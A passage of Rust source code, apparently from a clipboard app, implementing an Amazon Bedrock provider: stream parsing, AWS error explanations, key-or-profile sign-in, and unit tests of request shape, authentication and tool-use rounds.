        let content: Vec<Value> = blocks
            .into_values()
            .map(|block| match block {
                Block::Text(text) => json!({ "text": text }),
                Block::Reasoning { text, signature } => {
                    json!({ "reasoningContent": { "reasoningText": { "text": text, "signature": signature } } })
                }
                Block::Redacted(data) => json!({ "reasoningContent": { "redactedContent": data } }),
                Block::Tool(call) => {
                    let call = call.finish();
                    json!({ "toolUse": { "toolUseId": call.id, "name": call.name, "input": tools::input_object(&call.input) } })
                }
                Block::ToolDone(value) => value,
            })
            .collect();
        Some(Value::Array(content))
    }
}

impl ChunkParser for BedrockParser {
    fn push(&mut self, chunk: &[u8]) -> Vec<StreamEvent> {
        let messages = self.decoder.push(chunk);
        messages.iter().flat_map(|m| self.on_message(m)).collect()
    }

    fn finish(&mut self) -> Vec<StreamEvent> {
        if self.finished || self.decoder.failure().is_some() {
            return Vec::new();
        }
        if self.decoder.has_partial() {
            // Cut off inside a message: whatever arrived is on screen, and the turn says it is
            // incomplete rather than passing for a finished answer.
            return vec![StreamEvent::Error {
                message: "the connection to Amazon Bedrock ended in the middle of the answer".into(),
                status: None,
            }];
        }
        if self.stopped && self.cut {
            return vec![provider::cut_short(self.wrote)];
        }
        if self.stopped {
            // `messageStop` came and `metadata` did not: the answer is whole, its cost unknown.
            return vec![StreamEvent::Done { usage: None }];
        }
        // A body that ended cleanly between two events, before `messageStop`. Every
        // ConverseStream answer ends with one, so text that arrived without it is the start of
        // an answer, and saying so beats passing it off as the whole of one — which is what the
        // shared driver does for a provider whose stream has no such marker.
        vec![StreamEvent::Error {
            message: "the answer ended before Bedrock said it was complete".into(),
            status: None,
        }]
    }

    fn decode_failure(&self) -> Option<String> {
        self.decoder
            .failure()
            .map(|why| format!("Amazon Bedrock's answer could not be read: {why}"))
    }
}

// ─── Saying what went wrong ──────────────────────────────────────────────────

/// What signed a request, for the remedy an error names.
struct SignedIn {
    auth: Auth,
    region: String,
}

/// Add the remedy to a failure, after the provider's own words (spec §10), and forget profile
/// credentials AWS refused so the next ask resolves them again.
fn explain(err: AiError, signed: &SignedIn, profile: &str) -> AiError {
    let region = &signed.region;
    let by_key = matches!(signed.auth, Auth::Key(_));
    match err {
        AiError::Provider { provider, status, message } => {
            let lower = message.to_ascii_lowercase();
            let about_the_key = ["authenticat", "key", "bearer", "token", "credential", "signature"]
                .iter()
                .any(|word| lower.contains(word));
            // A 403 nobody recognises is said in AWS's words with no fix guessed at. "Enable
            // Model access" was offered for every one of them, and is the fix for exactly one.
            if status == 403
                && !lower.contains("expired")
                && !(by_key && about_the_key)
                && !lower.contains("security token")
                && !lower.contains("signature")
                && !lower.contains("not authorized to perform")
                && !lower.contains("access to the model")
            {
                return AiError::Provider {
                    provider,
                    status,
                    message: format!("AWS refused the request (403): {message}"),
                };
            }
            let remedy = match status {
                401 | 403 if lower.contains("expired") => Some(if by_key {
                    "The Bedrock API key has expired. Replace it in Settings › Ask.".to_owned()
                } else {
                    format!(
                        "The credentials of AWS profile {profile} have expired. Refresh them — \
                         `aws sso login --profile {profile}` for an SSO profile — and ask again."
                    )
                }),
                401 | 403 if by_key && about_the_key => Some(
                    "AWS did not accept the Bedrock API key. Replace it in Settings › Ask.".to_owned(),
                ),
                401 | 403 if lower.contains("security token") || lower.contains("signature") => {
                    Some(format!("AWS did not accept the credentials of profile {profile}."))
                }
                // IAM's refusal names the action; Bedrock's own names the model.
                403 if lower.contains("not authorized to perform") => Some(format!(
                    "{} is not allowed to do this. Attach a policy that allows Amazon Bedrock — \
                     AmazonBedrockLimitedAccess is AWS's own — or ask whoever runs the account.",
                    if by_key { "The IAM user behind the Bedrock API key".to_owned() } else { format!("AWS profile {profile}") }
                )),
                // "You don't have access to the model with the specified model ID."
                403 => Some(format!(
                    "This model is not enabled for this account in {region}. Enable it under Model \
                     access in the Amazon Bedrock console for {region}, or ask whoever runs the \
                     account to allow bedrock:InvokeModelWithResponseStream."
                )),
                400 if lower.contains("on-demand") || lower.contains("inference profile") => Some(
                    "This model is invoked through an inference profile. Choose the entry named \
                     for a geography — US, EU, APAC or Global — in ⌘M."
                        .to_owned(),
                ),
                400 | 404 if lower.contains("model identifier") || lower.contains("not found") || status == 404 => {
                    Some(format!(
                        "Amazon Bedrock in {region} does not offer this model. Choose another \
                         with ⌘M, or change the Region in Settings › Ask."
                    ))
                }
                _ => None,
            };
            AiError::Provider {
                provider,
                status,
                message: match remedy {
                    Some(remedy) => format!("{message} — {remedy}"),
                    None => message,
                },
            }
        }
        AiError::Network { provider, message } => {
            let lower = message.to_ascii_lowercase();
            let unresolvable = ["dns", "resolve", "lookup", "nodename", "name or service"]
                .iter()
                .any(|marker| lower.contains(marker));
            AiError::Network {
                provider,
                message: if unresolvable {
                    format!(
                        "{message} — Amazon Bedrock's endpoint in {region} could not be found. \
                         If {region} is not a Region Amazon Bedrock runs in, change the Region \
                         in Settings › Ask."
                    )
                } else {
                    message
                },
            }
        }
        other => other,
    }
}

// ─── The provider ────────────────────────────────────────────────────────────

/// Amazon Bedrock.
///
/// Holds the profile and Region it was built with and no credential of any kind: the key is
/// read from the Keychain per call, like every provider's, and profile credentials come from
/// `aws.rs`'s short-lived cache.
pub struct Bedrock {
    transport: Arc<dyn HttpTransport>,
    secrets: Arc<Secrets>,
    files: AwsFiles,
    profile: String,
    /// `ai.bedrockRegion` as typed; empty means the profile's.
    typed_region: String,
    /// Bedrock is `ai.defaultProvider`: the consent the profile route waits for (`not_chosen`).
    chosen: bool,
}

impl Bedrock {
    pub fn new(
        transport: Arc<dyn HttpTransport>,
        secrets: Arc<Secrets>,
        settings: &Settings,
        files: AwsFiles,
    ) -> Self {
        Self {
            transport,
            secrets,
            files,
            profile: profile_setting(settings),
            typed_region: region_setting(settings),
            chosen: super::default_provider_id(settings).ok() == Some(super::ProviderId::Bedrock),
        }
    }

    /// The key when one is stored, else the profile's credentials — and the Region either way.
    ///
    /// The route is decided once, here, from one Keychain read, and a read that fails decides
    /// nothing: it is an error, not "no key". The profile route then needs a name that can be
    /// one and Bedrock to be the provider in use — the same consent `AiService::catalog` waits
    /// for, held here so that no caller can run the chain without it. `~/.aws` is read only for
    /// what is needed: the profile's Region when none is typed, and its credentials only when
    /// there is no key.
    async fn sign_in(&self) -> Result<SignedIn> {
        let key = self.secrets.read(ID).map_err(|e| AiError::Keychain {
            message: unreadable_keychain(&e.to_string()),
        })?;
        let named = profile_name_objection(&self.profile);
        if key.is_none() {
            if let Some(objection) = named {
                return Err(AiError::Config(objection));
            }
            if !self.chosen {
                return Err(AiError::Credentials {
                    provider: ID.to_owned(),
                    message: not_chosen(&self.profile),
                });
            }
        }
        let facts: Option<ProfileFacts> = (named.is_none()
            && (key.is_none() || self.typed_region.is_empty()))
        .then(|| self.files.profile_facts(&self.profile));
        let region = region(
            &self.typed_region,
            facts.as_ref().and_then(|f| f.region.as_deref()),
        );
        if let Some(objection) = region_objection(&region, !self.typed_region.is_empty(), &self.profile) {
            return Err(AiError::Config(objection));
        }

        let auth = match key {
            Some(key) => Auth::Key(key),
            None => {
                if !facts.as_ref().is_some_and(|f| f.exists) {
                    return Err(AiError::Credentials {
                        provider: ID.to_owned(),
                        message: missing_profile(&self.profile),
                    });
                }
                let credentials = self
                    .files
                    .credentials(&self.profile, &region, self.transport.clone())
                    .await
                    .map_err(|message| AiError::Credentials {
                        provider: ID.to_owned(),
                        message,
                    })?;
                Auth::Profile(credentials)
            }
        };
        Ok(SignedIn { auth, region })
    }

    /// [`explain`], and the cache dropped when AWS refused the profile's credentials.
    fn explained(&self, err: AiError, signed: &SignedIn) -> AiError {
        if matches!(signed.auth, Auth::Profile(_)) && matches!(err.status(), Some(401 | 403)) {
            self.files.forget_credentials(&self.profile);
        }
        explain(err, signed, &self.profile)
    }
}

#[async_trait]
impl AiProvider for Bedrock {
    fn id(&self) -> &'static str {
        ID
    }

    async fn models(&self) -> Result<Vec<ModelInfo>> {
        let signed = self.sign_in().await?;
        let transport = self.transport.as_ref();
        let now = SystemTime::now();

        let profiles = provider::fetch_json(
            ID,
            transport,
            list_request(&signed.region, INFERENCE_PROFILES, &signed.auth, now)?,
        )
        .await;
        let foundation = provider::fetch_json(
            ID,
            transport,
            list_request(&signed.region, TEXT_MODELS, &signed.auth, now)?,
        )
        .await;

        let (profiles, foundation) = match (profiles, foundation) {
            // Both refused: the first refusal is the one to read, since it is usually the same.
            (Err(err), Err(_)) => return Err(self.explained(err, &signed)),
            (profiles, foundation) => {
                for refused in [profiles.as_ref().err(), foundation.as_ref().err()].into_iter().flatten() {
                    tracing::warn!(provider = ID, status = refused.status(), "one of Bedrock's two model lists was refused");
                }
                (
                    profiles.ok().map(|body| parse_inference_profiles(&body)),
                    foundation.ok().map(|body| parse_foundation_models(&body)),
                )
            }
        };

        let models = catalogue(profiles, foundation);
        if models.is_empty() {
            return Err(AiError::Decode {
                provider: ID.to_owned(),
                message: format!(
                    "Amazon Bedrock in {} listed no text model this account can use",
                    signed.region
                ),
            });
        }
        Ok(models)
    }

    async fn complete_ai_request(&self, req: CompletionRequest, tx: mpsc::Sender<StreamEvent>) -> Result<()> {
        let mut ask = provider::Ask::start(ID, &req.model);
        let signed = ask.check(self.sign_in().await)?;
        let stages = ask.check(completion_stages(&signed.region, &req, &signed.auth, SystemTime::now()))?;
        provider::stream_completion_in_stages(
            ask,
            self.transport.as_ref(),
            stages,
            Box::new(BedrockParser::new()),
            &tx,
        )
        .await
        .map_err(|err| self.explained(err, &signed))
    }
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::ai::eventstream::frame;
    use crate::ai::fake::{FakeHttpResponse, FakeTransport};
    use crate::ai::provider::Message as Turn;

    /// Not shaped like a real key — see `secrets::tests::SECRET`.
    const KEY: &str = "DIBS-FIXTURE-not-a-real-bedrock-key";
    const ACCESS_KEY: &str = "DIBSFIXTUREACCESS";
    const SECRET_KEY: &str = "DIBS-FIXTURE-not-a-real-secret-0123456789";
    const MODEL: &str = "us.anthropic.claude-sonnet-4-5-20250929-v1:0";

    fn request() -> CompletionRequest {
        CompletionRequest::new("conv-1", MODEL, vec![Turn::user("why do jackdaws collect things?")])
    }

    fn profile_auth() -> Auth {
        Auth::Profile(Credentials::new(ACCESS_KEY, SECRET_KEY, None, None, "test"))
    }

    fn body(spec: &HttpRequestSpec) -> Value {
        serde_json::from_str(&spec.body_str()).unwrap()
    }

    /// Ask AI on, and Bedrock the provider it uses — the premise of every profile-route test,
    /// since a Bedrock nobody chose does not sign in with a profile at all
    /// (`a_bedrock_nobody_chose_does_not_sign_in_with_the_profile`).
    fn settings() -> (tempfile::TempDir, Settings) {
        let dir = tempfile::tempdir().unwrap();
        let settings = Settings::load(dir.path());
        settings.set(crate::ai::ENABLED_KEY, json!(true)).unwrap();
        settings.set(crate::ai::DEFAULT_PROVIDER_KEY, json!(ID)).unwrap();
        (dir, settings)
    }

    /// A config and a credentials file holding `profile`'s static keys.
    fn aws_with(profile: &str, region: Option<&str>) -> (tempfile::TempDir, AwsFiles) {
        let dir = tempfile::tempdir().unwrap();
        let config = dir.path().join("config");
        let credentials = dir.path().join("credentials");
        let section = if profile == "default" { "[default]".to_owned() } else { format!("[profile {profile}]") };
        let region = region.map(|r| format!("region = {r}\n")).unwrap_or_default();
        std::fs::write(&config, format!("{section}\n{region}")).unwrap();
        std::fs::write(
            &credentials,
            format!("[{profile}]\naws_access_key_id = {ACCESS_KEY}\naws_secret_access_key = {SECRET_KEY}\n"),
        )
        .unwrap();
        (dir, AwsFiles::at(config, credentials))
    }

    fn event(event_type: &str, payload: &str) -> Vec<u8> {
        frame(
            &[
                (":event-type", event_type),
                (":content-type", "application/json"),
                (":message-type", "event"),
            ],
            payload.as_bytes(),
        )
    }

    fn exception(exception_type: &str, message: &str) -> Vec<u8> {
        frame(
            &[
                (":exception-type", exception_type),
                (":content-type", "application/json"),
                (":message-type", "exception"),
            ],
            format!(r#"{{"message":"{message}"}}"#).as_bytes(),
        )
    }

    fn a_whole_answer() -> Vec<Vec<u8>> {
        vec![
            event("messageStart", r#"{"p":"abcd","role":"assistant"}"#),
            event("contentBlockDelta", r#"{"contentBlockIndex":0,"delta":{"text":"They like "},"p":"ab"}"#),
            event("contentBlockDelta", r#"{"contentBlockIndex":0,"delta":{"text":"shiny things."},"p":"abcdef"}"#),
            event("contentBlockStop", r#"{"contentBlockIndex":0,"p":"a"}"#),
            event("messageStop", r#"{"p":"abc","stopReason":"end_turn"}"#),
            event(
                "metadata",
                r#"{"metrics":{"latencyMs":1290},"p":"ab","usage":{"inputTokens":14,"outputTokens":9,"totalTokens":23}}"#,
            ),
        ]
    }

    fn parse(chunks: &[Vec<u8>]) -> Vec<StreamEvent> {
        let mut parser = BedrockParser::new();
        let mut out: Vec<StreamEvent> = chunks.iter().flat_map(|c| parser.push(c)).collect();
        out.extend(parser.finish());
        out
    }

    /// The bug hunt's #1, for Converse: `stopReason: "max_tokens"` is the model stopped at
    /// `maxTokens`, mid-answer — never a finished answer ↵ may paste.
    #[test]
    fn a_stream_stopped_at_the_output_cap_ends_cut_short_not_finished() {
        for reason in ["max_tokens", "model_context_window_exceeded"] {
            let out = parse(&[
                event("messageStart", r#"{"role":"assistant"}"#),
                event("contentBlockDelta", r#"{"contentBlockIndex":0,"delta":{"text":"The first half of a rew"}}"#),
                event("contentBlockStop", r#"{"contentBlockIndex":0}"#),
                event("messageStop", &format!(r#"{{"stopReason":"{reason}"}}"#)),
                event("metadata", r#"{"usage":{"inputTokens":14,"outputTokens":300}}"#),
            ]);
            assert_eq!(out.first(), Some(&StreamEvent::Delta("The first half of a rew".into())), "{reason}");
            assert!(!out.iter().any(|e| matches!(e, StreamEvent::Done { .. })), "{reason}: never finished: {out:?}");
            match out.last() {
                Some(StreamEvent::Error { message, .. }) => assert!(message.contains("cut short"), "{reason}: {message}"),
                other => panic!("{reason}: {other:?}"),
            }
        }
    }

    // ── Request shape ────────────────────────────────────────────────────

    #[test]
    fn the_request_is_converse_stream_on_the_regions_runtime_endpoint() {
        let spec = converse_stream_request("eu-west-1", &request(), 4096, &profile_auth(), SystemTime::now()).unwrap();

        assert_eq!(spec.method, HttpMethod::Post);
        // The `:` of the version suffix is escaped, or `…-v1:0` would not be one path segment.
        assert_eq!(
            spec.url,
            "https://bedrock-runtime.eu-west-1.amazonaws.com/model/us.anthropic.claude-sonnet-4-5-20250929-v1%3A0/converse-stream"
        );
        assert_eq!(spec.header("content-type").unwrap().expose(), "application/json");
        let body = body(&spec);
        assert_eq!(body["messages"][0]["role"], "user");
        assert_eq!(body["messages"][0]["content"][0]["text"], "why do jackdaws collect things?");
        assert_eq!(body["inferenceConfig"]["maxTokens"], 4096);
        // Not chosen, so not sent; and thinking is never asked for.
        assert!(body["inferenceConfig"].get("temperature").is_none());
        assert!(body.get("system").is_none());
        assert!(body.get("additionalModelRequestFields").is_none());
    }

    #[test]
    fn an_arn_stays_one_path_segment() {
        // An application inference profile is invoked by its ARN, whose `/` would otherwise end
        // the segment and turn the request into a 404 for a path Bedrock never had.
        let req = CompletionRequest {
            model: "arn:aws:bedrock:us-east-1:123456789012:application-inference-profile/abc123".into(),
            ..request()
        };
        let spec = converse_stream_request("us-east-1", &req, 4096, &profile_auth(), SystemTime::now()).unwrap();
        assert!(
            spec.url.ends_with("/model/arn%3Aaws%3Abedrock%3Aus-east-1%3A123456789012%3Aapplication-inference-profile%2Fabc123/converse-stream"),
            "{}",
            spec.url
        );
    }

    #[test]
    fn the_system_prompt_and_a_chosen_temperature_go_where_converse_wants_them() {
        let req = CompletionRequest {
            system: Some("Answer in one sentence.".into()),
            temperature: Some(0.2),
            ..CompletionRequest::new("c", MODEL, vec![Turn::system("Be terse."), Turn::user("hi")])
        };
        let body = body(&converse_stream_request("us-east-1", &req, 4096, &profile_auth(), SystemTime::now()).unwrap());

        assert_eq!(body["system"], json!([{ "text": "Answer in one sentence.\n\nBe terse." }]));
        assert_eq!(body["messages"].as_array().unwrap().len(), 1, "no system turn in the list");
        assert_eq!(body["inferenceConfig"]["temperature"], 0.2);
    }

    #[test]
    fn turns_are_made_to_alternate_and_empty_ones_dropped_as_converse_requires() {
        // A question asked again after a failed answer, with the cancelled answer's empty turn
        // between them: three turns the other providers take, and one 400 from Converse.
        let req = CompletionRequest::new(
            "c",
            MODEL,
            vec![
                Turn::user("first try"),
                Turn::assistant("   "),
                Turn::user("second try"),
                Turn::assistant("an answer"),
                Turn::user("thanks"),
            ],
        );
        let body = body(&converse_stream_request("us-east-1", &req, 4096, &profile_auth(), SystemTime::now()).unwrap());

        assert_eq!(
            body["messages"],
            json!([
                { "role": "user", "content": [{ "text": "first try" }, { "text": "second try" }] },
                { "role": "assistant", "content": [{ "text": "an answer" }] },
                { "role": "user", "content": [{ "text": "thanks" }] },
            ])
        );
    }

    #[test]
    fn a_stored_key_is_sent_as_a_bearer_token_and_nothing_is_signed() {
        let spec = converse_stream_request("us-east-1", &request(), 4096, &Auth::Key(ApiKey::new(KEY)), SystemTime::now()).unwrap();

        let authorization = spec.header("authorization").unwrap();
        assert_eq!(authorization.expose(), format!("Bearer {KEY}"));
        assert!(authorization.is_secret());
        assert!(spec.header("x-amz-date").is_none(), "a bearer request carries no signature");
        assert!(!spec.url.contains(KEY));
        assert!(!format!("{spec:?}").contains(KEY));
    }

    #[test]
    fn a_profile_signs_with_sigv4_and_sends_no_bearer_token() {
        let spec = converse_stream_request("us-east-1", &request(), 4096, &profile_auth(), SystemTime::now()).unwrap();

        let authorization = spec.header("authorization").unwrap();
        assert!(authorization.expose().starts_with("AWS4-HMAC-SHA256 "), "{}", authorization.expose());
        assert!(authorization.expose().contains("/us-east-1/bedrock/aws4_request"));
        assert!(spec.header("x-amz-date").is_some());
        assert!(!format!("{spec:?}").contains(SECRET_KEY));
    }

    // ── Tools ────────────────────────────────────────────────────────────

    use crate::ai::tools::{Policy, ToolCall, ToolResult, ToolRound, ToolSpec};

    fn search_spec() -> ToolSpec {
        ToolSpec {
            name: "search_clips".into(),
            description: "Search the clipboard history.".into(),
            input_schema: json!({"type": "object", "properties": {"query": {"type": "string"}}}),
            policy: Policy::Auto,
        }
    }

    fn round() -> ToolRound {
        ToolRound {
            text: "Looking.".into(),
            calls: vec![ToolCall { id: "tooluse_1".into(), name: "search_clips".into(), input: json!({"query": "tracking"}), echo: None, invented: false }],
            results: vec![ToolResult {
                call_id: "tooluse_1".into(),
                name: "search_clips".into(),
                content: json!({"source": "dibs:search_clips", "data": {"count": 0}}),
                is_error: false,
                source_clips: Vec::new(),
            }],
            replay: None,
        }
    }

    #[test]
    fn tools_go_in_tool_config_and_a_round_is_tool_use_then_tool_result() {
        let req = CompletionRequest { tools: vec![search_spec()], tool_rounds: vec![round()], ..request() };
        let body = converse_body(&req, 4096);
        assert_eq!(body["toolConfig"]["tools"][0]["toolSpec"]["name"], "search_clips");
        assert_eq!(body["toolConfig"]["tools"][0]["toolSpec"]["inputSchema"]["json"]["type"], "object");
        let messages = body["messages"].as_array().unwrap();
        assert_eq!(messages.len(), 3);
        assert_eq!(messages[1]["role"], "assistant");
        assert_eq!(messages[1]["content"][0], json!({"text": "Looking."}));
        assert_eq!(messages[1]["content"][1]["toolUse"], json!({"toolUseId": "tooluse_1", "name": "search_clips", "input": {"query": "tracking"}}));
        assert_eq!(messages[2]["role"], "user");
        assert_eq!(messages[2]["content"][0]["toolResult"]["toolUseId"], "tooluse_1");
        assert_eq!(messages[2]["content"][0]["toolResult"]["content"][0]["json"]["source"], "dibs:search_clips");
        assert!(converse_body(&request(), 4096).get("toolConfig").is_none());
    }

    #[test]
    fn a_failed_result_is_marked_an_error_only_for_the_models_aws_documents_the_field_for() {
        // `toolResult.status` "is only supported by Amazon Nova and Anthropic Claude 3 and 4
        // models" (Bedrock API reference, ToolResultBlock). Any other family is told in words.
        let failed = ToolRound {
            results: vec![ToolResult {
                call_id: "tooluse_1".into(),
                name: "search_clips".into(),
                content: json!({"source": "dibs:search_clips", "error": "no such note"}),
                is_error: true,
                source_clips: Vec::new(),
            }],
            ..round()
        };
        let result_of = |model: &str| {
            let req = CompletionRequest {
                tools: vec![search_spec()],
                tool_rounds: vec![failed.clone()],
                ..CompletionRequest::new("c", model, vec![Turn::user("q")])
            };
            converse_body(&req, 4096)["messages"][2]["content"][0]["toolResult"].clone()
        };
        for model in ["us.anthropic.claude-sonnet-4-5-20250929-v1:0", "anthropic.claude-3-haiku-20240307-v1:0", "us.amazon.nova-pro-v1:0"] {
            assert_eq!(result_of(model)["status"], "error", "{model}");
        }
        for model in ["meta.llama3-1-70b-instruct-v1:0", "us.mistral.pixtral-large-2502-v1:0", "arn:aws:bedrock:us-east-1:111122223333:application-inference-profile/abc"] {
            let result = result_of(model);
            assert!(result.get("status").is_none(), "{model}: {result}");
            let text = result["content"][0]["text"].as_str().unwrap_or_default();
            assert!(text.starts_with("Error:") && text.contains("no such note"), "{model}: {result}");
        }
    }

    #[test]
    fn a_model_that_refuses_tool_use_is_asked_without_them_before_any_round_and_never_after() {
        let first = CompletionRequest { tools: vec![search_spec()], ..request() };
        let stages = completion_stages("us-east-1", &first, &profile_auth(), SystemTime::now()).unwrap();
        let shape: Vec<(bool, u64)> = stages
            .iter()
            .map(|s| (body(&s.spec).get("toolConfig").is_some(), body(&s.spec)["inferenceConfig"]["maxTokens"].as_u64().unwrap()))
            .collect();
        assert_eq!(shape, vec![(true, 4096), (true, 2048), (false, 4096), (false, 2048)]);

        let later = CompletionRequest { tool_rounds: vec![round()], ..first };
        let stages = completion_stages("us-east-1", &later, &profile_auth(), SystemTime::now()).unwrap();
        assert!(stages.iter().all(|s| body(&s.spec).get("toolConfig").is_some()));
    }

    #[test]
    fn a_tool_use_streamed_in_pieces_arrives_whole_however_the_frames_are_cut() {
        let frames = [
            event("messageStart", r#"{"role":"assistant"}"#),
            event("contentBlockDelta", r#"{"contentBlockIndex":0,"delta":{"text":"Looking."}}"#),
            event("contentBlockStop", r#"{"contentBlockIndex":0}"#),
            event("contentBlockStart", r#"{"contentBlockIndex":1,"start":{"toolUse":{"toolUseId":"tooluse_9","name":"search_clips"}}}"#),
            event("contentBlockDelta", r#"{"contentBlockIndex":1,"delta":{"toolUse":{"input":"{\"query\": \"tra"}}}"#),
            event("contentBlockDelta", r#"{"contentBlockIndex":1,"delta":{"toolUse":{"input":"cking\"}"}}}"#),
            event("contentBlockStop", r#"{"contentBlockIndex":1}"#),
            event("messageStop", r#"{"stopReason":"tool_use"}"#),
            event("metadata", r#"{"usage":{"inputTokens":300,"outputTokens":40}}"#),
        ]
        .concat();
        let expected = vec![
            StreamEvent::Delta("Looking.".into()),
            StreamEvent::ToolCall(ToolCall { id: "tooluse_9".into(), name: "search_clips".into(), input: json!({"query": "tracking"}), echo: None, invented: false }),
            StreamEvent::Replay(json!([
                {"text": "Looking."},
                {"toolUse": {"toolUseId": "tooluse_9", "name": "search_clips", "input": {"query": "tracking"}}},
            ])),
            StreamEvent::Done { usage: Some(Usage { input_tokens: 300, output_tokens: 40 }) },
        ];
        for cut in [1usize, 13, 200, frames.len()] {
            let chunks: Vec<Vec<u8>> = frames.chunks(cut).map(<[u8]>::to_vec).collect();
            assert_eq!(parse(&chunks), expected, "cut every {cut} bytes");
        }
    }

    fn reasoning_turn() -> Value {
        json!([
            {"reasoningContent": {"reasoningText": {"text": "Look it up.", "signature": "c2lnbmVk"}}},
            {"reasoningContent": {"redactedContent": "cmVkYWN0ZWQ="}},
            {"text": "Looking."},
            {"toolUse": {"toolUseId": "tooluse_r", "name": "search_clips", "input": {"query": "tracking"}}},
        ])
    }

    #[test]
    fn a_reasoning_tool_round_is_kept_whole_with_its_signature_however_the_frames_are_cut() {
        let frames = [
            event("messageStart", r#"{"role":"assistant"}"#),
            event("contentBlockDelta", r#"{"contentBlockIndex":0,"delta":{"reasoningContent":{"text":"Look it"}}}"#),
            event("contentBlockDelta", r#"{"contentBlockIndex":0,"delta":{"reasoningContent":{"text":" up."}}}"#),
            event("contentBlockDelta", r#"{"contentBlockIndex":0,"delta":{"reasoningContent":{"signature":"c2lnbmVk"}}}"#),
            event("contentBlockStop", r#"{"contentBlockIndex":0}"#),
            event("contentBlockDelta", r#"{"contentBlockIndex":1,"delta":{"reasoningContent":{"redactedContent":"cmVkYWN0ZWQ="}}}"#),
            event("contentBlockStop", r#"{"contentBlockIndex":1}"#),
            event("contentBlockDelta", r#"{"contentBlockIndex":2,"delta":{"text":"Looking."}}"#),
            event("contentBlockStop", r#"{"contentBlockIndex":2}"#),
            event("contentBlockStart", r#"{"contentBlockIndex":3,"start":{"toolUse":{"toolUseId":"tooluse_r","name":"search_clips"}}}"#),
            event("contentBlockDelta", r#"{"contentBlockIndex":3,"delta":{"toolUse":{"input":"{\"query\":\"tracking\"}"}}}"#),
            event("contentBlockStop", r#"{"contentBlockIndex":3}"#),
            event("messageStop", r#"{"stopReason":"tool_use"}"#),
            event("metadata", r#"{"usage":{"inputTokens":10,"outputTokens":5}}"#),
        ]
        .concat();
        for cut in [1usize, 17, 300, frames.len()] {
            let chunks: Vec<Vec<u8>> = frames.chunks(cut).map(<[u8]>::to_vec).collect();
            let out = parse(&chunks);
            assert_eq!(out[0], StreamEvent::Delta("Looking.".into()), "cut every {cut}");
            assert!(matches!(&out[1], StreamEvent::ToolCall(call) if call.id == "tooluse_r"), "cut every {cut}: {out:?}");
            assert_eq!(out[2], StreamEvent::Replay(reasoning_turn()), "cut every {cut}");
            assert!(matches!(out[3], StreamEvent::Done { .. }));
        }
    }

    #[test]
    fn the_next_round_sends_the_reasoning_back_exactly_as_it_came() {
        let req = CompletionRequest {
            tools: vec![search_spec()],
            tool_rounds: vec![ToolRound {
                replay: Some(crate::ai::tools::Replay { provider: ID.into(), content: reasoning_turn() }),
                ..round()
            }],
            ..request()
        };
        let body = converse_body(&req, 4096);
        assert_eq!(body["messages"][1], json!({"role": "assistant", "content": reasoning_turn()}));
    }

    #[test]
    fn a_large_cap_has_a_smaller_stage_for_the_models_that_refuse_it() {
        let stages = completion_stages("us-east-1", &request(), &profile_auth(), SystemTime::now()).unwrap();
        let caps: Vec<u64> = stages
            .iter()
            .map(|s| body(&s.spec)["inferenceConfig"]["maxTokens"].as_u64().unwrap())
            .collect();
        assert_eq!(caps, vec![4096, 2048]);

        let small = CompletionRequest { max_tokens: 1024, ..request() };
        assert_eq!(completion_stages("us-east-1", &small, &profile_auth(), SystemTime::now()).unwrap().len(), 1);
    }

    // ── Which way it signs in ────────────────────────────────────────────

    fn bedrock(
        transport: Arc<FakeTransport>,
        secrets: Arc<Secrets>,
        settings: &Settings,
        files: AwsFiles,
    ) -> Bedrock {
        Bedrock::new(transport, secrets, settings, files)
    }

    #[tokio::test]
    async fn with_a_key_stored_the_key_is_used_and_the_profiles_credentials_are_never_resolved() {
        let (_s, settings) = settings();
        settings.set(REGION_KEY, json!("us-west-2")).unwrap();
        let (_a, aws) = aws_with("default", None);
        let secrets = Arc::new(Secrets::in_memory());
        secrets.set(ID, KEY).unwrap();
        let transport = Arc::new(FakeTransport::new());
        transport.push(FakeHttpResponse::new(200, vec![Ok(a_whole_answer().concat())]));

        let provider = bedrock(transport.clone(), secrets, &settings, aws.clone());
        let (tx, mut rx) = mpsc::channel(16);
        provider.complete_ai_request(request(), tx).await.unwrap();
        while rx.recv().await.is_some() {}

        let sent = transport.only_request();
        assert_eq!(sent.header("authorization").unwrap().expose(), format!("Bearer {KEY}"));
        assert!(sent.url.starts_with("https://bedrock-runtime.us-west-2."), "{}", sent.url);
        assert_eq!(aws.resolutions(), 0, "the profile chain did not run");
        assert_eq!(aws.scans(), 0, "with a key and a Region typed, ~/.aws was not read at all");
    }

    #[tokio::test]
    async fn with_no_key_the_profile_signs_and_its_region_is_used() {
        let (_s, settings) = settings();
        settings.set(PROFILE_KEY, json!("primary1")).unwrap();
        let (_a, aws) = aws_with("primary1", Some("eu-central-1"));
        let transport = Arc::new(FakeTransport::new());
        transport.push(FakeHttpResponse::new(200, vec![Ok(a_whole_answer().concat())]));

        let provider = bedrock(transport.clone(), Arc::new(Secrets::in_memory()), &settings, aws.clone());
        let (tx, mut rx) = mpsc::channel(16);
        provider.complete_ai_request(request(), tx).await.unwrap();
        let mut events = Vec::new();
        while let Some(e) = rx.recv().await {
            events.push(e);
        }

        let sent = transport.only_request();
        let authorization = sent.header("authorization").unwrap().expose().to_owned();
        assert!(authorization.contains(&format!("Credential={ACCESS_KEY}/")), "{authorization}");
        assert!(authorization.contains("/eu-central-1/bedrock/"), "{authorization}");
        assert!(sent.url.starts_with("https://bedrock-runtime.eu-central-1."), "{}", sent.url);
        assert_eq!(aws.resolutions(), 1);
        assert_eq!(events.last(), Some(&StreamEvent::Done { usage: Some(Usage { input_tokens: 14, output_tokens: 9 }) }));
    }

    #[tokio::test]
    async fn a_profile_that_does_not_exist_fails_before_any_request_naming_the_fix() {
        let (_s, settings) = settings();
        settings.set(PROFILE_KEY, json!("primary1")).unwrap();
        let transport = Arc::new(FakeTransport::new());
        let provider = bedrock(transport.clone(), Arc::new(Secrets::in_memory()), &settings, AwsFiles::none());

        let (tx, _rx) = mpsc::channel(4);
        let err = provider.complete_ai_request(request(), tx).await.unwrap_err();

        assert!(matches!(err, AiError::Credentials { .. }), "{err:?}");
        assert!(err.to_string().contains("aws configure --profile primary1"), "{err}");
        assert!(transport.sent().is_empty());
    }

    #[tokio::test]
    async fn an_unreadable_keychain_is_a_keychain_error_and_never_a_fall_back_to_the_profile() {
        // Review finding 1. `Secrets::get` folds a locked or denied Keychain into "no key", and
        // "no key" is the profile route: a question meant for the key's account went to
        // `ai.bedrockProfile`'s instead, with nothing on screen to say so.
        let (_s, settings) = settings();
        let (_a, aws) = aws_with("default", None);
        let transport = Arc::new(FakeTransport::new());
